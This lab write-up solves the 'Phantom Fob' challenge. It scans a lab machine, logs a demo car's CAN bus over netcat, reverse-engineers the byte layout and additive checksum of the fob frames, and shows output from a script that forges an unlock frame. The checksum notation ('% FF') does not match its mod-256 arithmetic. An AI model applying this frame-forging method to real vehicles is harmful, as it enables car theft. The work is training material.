# Phantom Fob

## Description
 The fob locks but won’t unlock. Codes change every second, forge the signal; don’t replay it.
 
 Modern cars have an internal network called the CAN Bus. Every part of the car: doors, dashboard, engine, talks to every other part by broadcasting little messages onto this shared wire. In this room you're plugged into the CAN bus of a demo vehicle. You've been given a key fob that can Lock the car and sound the Horn, but has no Unlock button. The manufacturer claims the unlock command "can't be copied." Your job is to watch the car's messages, work out how the door commands are built, and craft the Unlock message yourself.

## Solution

### 1. Reconnaissance & Access
Although the ip address of the lab machine is given (```10.128.148.148```), it is still good practice to scan the target network. Using the command ```nmap -sn 10.128.148.0/24``` returns 2 discoverable hosts, one of which is the target lab machine, while the other is ```10.128.148.23```.

Upon confirming the target's presence, a thorough port scan of the target using ```nmap -p- 10.128.148.148``` reveals 3 open ports:

```
1. ssh (22)
2. http-proxy (8080)
3. unknown  (29536)
```

Browsing to port ```8080``` leads to a web interface of the fob, allowing the user lock to the vehicle, blow its horn and arm/disarm the immobiliser.

Port ```29536``` is the default port for ```socketcand```, which gives raw TCP access to the vehicle's CAN bus. By connecting to this bus, the traffic can be analysed in order to reverse-engineer and forge an unlock command.

#### i. Idle logging
The relevant frames in the traffic must first be identified. Using netcat, a TCP connection to the CAN bus is opened and logged for a few seconds, without interacting with the fob's web interface first:
```
nc 10.128.148.148 29536 > logs/can_log_idle.txt
```

The live streaming of its raw frames is enabled by first attaching to the CAN interface (```can0```) and then enabling raw frame streaming:
```
< open can0 >
< rawmode >
```

#### ii. Sequential button logging
Then, another netcat session is logged; this time with interaction with the web interface:
```
nc 10.128.148.148 29536 > logs/can_log_button_interactions.txt
< open can0 >
< rawmode >
```
Buttons pressed in order:
```
01. lock
02. lock
03. horn
04. horn
05. horn
06. arm
07. disarm
08. disarm
09. arm
10. horn
11. horn
12. lock
13. lock
```

#### iii. Simultaneous button logging
Since the codes change every second (as stated in the description), having a dataset of simultaneously sent requests can also prove to be useful.
```
nc 10.128.148.148 29536 > logs/can_log_sim_commands.txt
< open can0 >
< rawmode >
```

In another terminal window, the following web request can be executed to signal all 4 button presses at once. The netcat session can be ended after the curl response:
```
curl -sS -X POST http://10.128.148.148:8080/press \
    -H 'Content-Type: application/json' \
    -d '{"button":"LOCK"}' &

curl -sS -X POST http://10.128.148.148:8080/press \
    -H 'Content-Type: application/json' \
    -d '{"button":"HORN"}' &

curl -sS -X POST http://10.128.148.148:8080/press \
    -H 'Content-Type: application/json' \
    -d '{"button":"IMMOB_ARM"}' &

curl -sS -X POST http://10.128.148.148:8080/press \
    -H 'Content-Type: application/json' \
    -d '{"button":"IMMOB_DISARM"}' &

wait
```

### 2. Traffic analysis
All log files are first made human-readable and easier to filter, by listing 1 frame per line:
```
sed -i 's/>/>\n/g' logs/can_log_idle.txt
sed -i 's/>/>\n/g' logs/can_log_button_interactions.txt
sed -i 's/>/>\n/g' logs/can_log_sim_commands.txt
```

Next, in order to find the relevant frames, the unique CAN IDs listed in both files are listed using awk:
```
awk '{print $3}' logs/can_log_idle.txt | sort -u
awk '{print $3}' logs/can_log_button_interactions.txt | sort -u
```
The button interaction logs appear to list an extra CAN ID: ```3EB```. This is therefore the CAN ID of the relevant frames. The payload of these frames can now easily be studied by filtering the logs on this ID.

#### i. Sequential button press logs
```
sort logs/can_log_button_interactions.txt | grep 3EB
```
Output:
```
< frame 3EB 1796581632.773847 787e0b409e67be57 >
< frame 3EB 1796581633.902807 c27e0b416467be68 >
< frame 3EB 1796581636.903182 1c270b429d67bea5 >
< frame 3EB 1796581638.127309 68270b43df67be34 >
< frame 3EB 1796581639.368386 3d270b44b367bede >
< frame 3EB 1796581642.214017 19cf0b455267be02 >
< frame 3EB 1796581643.753088 88070b464367be9b >
< frame 3EB 1796581645.172113 35070b477e67be84 >
< frame 3EB 1796581646.884184 accf0b485067be96 >
< frame 3EB 1796581648.838286 01270b497e67be72 >
< frame 3EB 1796581649.226561 01270b4a7e67be73 >
< frame 3EB 1796581651.318335 647e0b4bf867bea8 >
< frame 3EB 1796581651.631073 b67e0b4cb267beb5 >
```

#### ii. Simultaneous commands logs
```
sort logs/can_log_sim_commands.txt | grep 3EB
```

Output:
```
< frame 3EB 1796581830.827952 9f7e0b4dbe67beab >
< frame 3EB 1796581830.828763 9fcf0b4ebe67befd >
< frame 3EB 1796581830.832632 9f270b4fbe67be56 >
< frame 3EB 1796581830.832814 9f070b50be67be37 >
```
### 3. Payload Breakdown
Each frame contains the ```CAN ID```, ```timestamp``` and finally its ```8-byte payload```.

The second byte (```B1```) of the payload appears to be the **command byte**, describing the button pressed.

```B3``` seems to be the **counter byte**, as its value increases by 1 each frame.

```B2```, ```B5``` and ```B6``` stay **constant** throughout the interaction.

```B0``` and ```B4``` seem to be **time dependent** as they are the same for every frame when sent simultaneously, while they differ in the sequential logs. These bytes must be related to the challenge the vehicle sends out every second.

The remaining byte ```B7``` can therefore only be the integrity checksum.

#### i. ```B7``` breakdown
The integrity checksum can be calculated in multiple ways. For this challenge, trial and error will be used to determine how the checksum is calculated here.

The first 2 frames of the sequential button press logs will be used for this.
```
< frame 3EB 1796581632.773847 787e0b409e67be57 >
< frame 3EB 1796581633.902807 c27e0b416467be68 >
```

**Possibility 1: XOR**

To check if ```B7``` is an XOR-checksum, 2 of the obtained frames are required. The XOR-sum of all the bytes of a payload must be taken to obtain the possible constant value for the calculation.

```
78 ⊻ 7E ⊻ 0B ⊻ 40 ⊻ 9E ⊻ 67 ⊻ BE ⊻ 57 = 5D
```
```
C2 ⊻ 7E ⊻ 0B ⊻ 41 ⊻ 64 ⊻ 67 ⊻ BE ⊻ 5D = 16

16 != 68 (Integrity Byte of the second frame)
```

NOT an XOR-checksum!

**Possibility 2: Additive**

```
B7 - sum(B0..B6) % FF = constant
```
```
sum(B0..B6) % FF = 304 % FF = 04
57 - 04 = 53
```
```
(53+C2+7E+0B+41+64+67+BE) % FF
= 368 % FF
= 68 => Byte 7 of the second frame!
```
This confirms that the integrity checksum is additive!

#### ii. ```B0``` and ```B4``` breakdown
The following script can be used to count the number of frames per CAN ID in the log files. This is done in order to figure out which CAN ID(s) may be related to the challenge the vehicle sends out, with which the fob generates the bytes in question.
```
# Script credit to Mr. Djilal Ayed (see end of document)
for file in logs/can_log_idle logs/can_log_button_interactions logs/can_log_sim_commands; do
   echo "$file"

   tr '<' '\n' < "$file.txt" |
   awk 'toupper($1)=="FRAME" {
       count[toupper($2)]++
   }
   END {
       for (id in count)
           print count[id], id
   }' |
    sort -n
done
```
Output divided in parts for readability and partially omitted to save space:
```
logs/can_log_idle
17 2CC
76 1B7
76 1D9
.
.
.
```
```
logs/can_log_button_interactions
13 3EB
37 2CC
164 1B7
164 2F3
.
.
.
```
```
logs/can_log_sim_commands
4 3EB
44 2CC
197 1B7
197 2F3
.
.
.
```
The frames with CAN ID ```2CC``` seem to be transmitted every second, making this CAN ID the most likely candidate for the ```challenge``` frames.

```
cat logs/can_log_sim_commands.txt | grep -E "3EB|2CC"
```

Output:
```
< frame 2CC 1796581829.752578 c5e4750000000000 >
< frame 2CC 1796581830.654427 5cb1760000000000 >
< frame 3EB 1796581830.827952 9f7e0b4dbe67beab >
< frame 3EB 1796581830.828763 9fcf0b4ebe67befd >
< frame 3EB 1796581830.832632 9f270b4fbe67be56 >
< frame 3EB 1796581830.832814 9f070b50be67be37 >
< frame 2CC 1796581831.553838 935d770000000000 >
< frame 2CC 1796581832.454192 742d780000000000 >
```


```
cat logs/can_log_button_interactions.txt | grep -E "3EB|2CC"
```

Relevant output snippets:

```
< frame 2CC 1796581636.202672 48aa9e0000000000 >
< frame 3EB 1796581636.903182 1c270b429d67bea5 >
< frame 2CC 1796581637.103003 f0449f0000000000 >
< frame 2CC 1796581638.003138 1ab8a00000000000 >
< frame 3EB 1796581638.127309 68270b43df67be34 >
< frame 2CC 1796581638.903423 0f04a10000000000 >
< frame 3EB 1796581639.368386 3d270b44b367bede >
< frame 2CC 1796581639.803523 2b34a20000000000 >
```

```
< frame 2CC 1796581648.805696 c0f1ac0000000000 >
< frame 3EB 1796581648.838286 01270b497e67be72 >
< frame 3EB 1796581649.226561 01270b4a7e67be73 >
< frame 2CC 1796581649.705874 b7a8ad0000000000 >
< frame 2CC 1796581650.605971 cc87ae0000000000 >
< frame 3EB 1796581651.318335 647e0b4bf867bea8 >
< frame 2CC 1796581651.506231 a3ddaf0000000000 >
< frame 3EB 1796581651.631073 b67e0b4cb267beb5 >
< frame 2CC 1796581652.406544 8456b00000000000 >
```

This means it is not required to know exactly how ```B0``` and ```B4``` are calculated. The unlock script just needs to trigger a real Lock press through the web UI's own backend (```POST /press {"button": "LOCK"}```), capture the resulting genuine fob-generated frame under that exact challenge, and then only mutate the command and counter bytes of that real frame and finally recompute the checksum. Every other byte stays untouched!

Entering the obtained configuration values into the script ```phantom_fob_toolkit.py``` unlocks the vehicle and shows the flag!

```
~$ python3 phantom_fob_toolkit.py 
Baseline status: {'locked': True, 'immob': False, 'horn': False, 'speed': 33.89, 'turn': 2, 'fps': 207, 'seen_ids': 13, 'flag': None}
Waiting for a fresh challenge and capturing a genuine signed frame...
Captured genuine frame: D77E0B65BE67BEFB
Observed 'LOCK' command byte: 0x7E
Checksum offset derived: 0x53 (mode=additive)
Next counter to use: 0x66
Sent 252 candidate frames.
Status after burst: {'locked': False, 'immob': True, 'horn': False, 'speed': 35.25, 'turn': 0, 'fps': 219, 'seen_ids': 14, 'flag': 'THM{***}'}

Success! locked=False flag='THM{***}'
```

----
A big thank you to [Mr. Djalil Ayed](https://www.youtube.com/@djalilayed) for his comprehensive [tutorial](https://www.youtube.com/watch?v=hpM84hdaH4k) for this challenge. It helped a newbie like myself understand the different aspects of this lab very well.
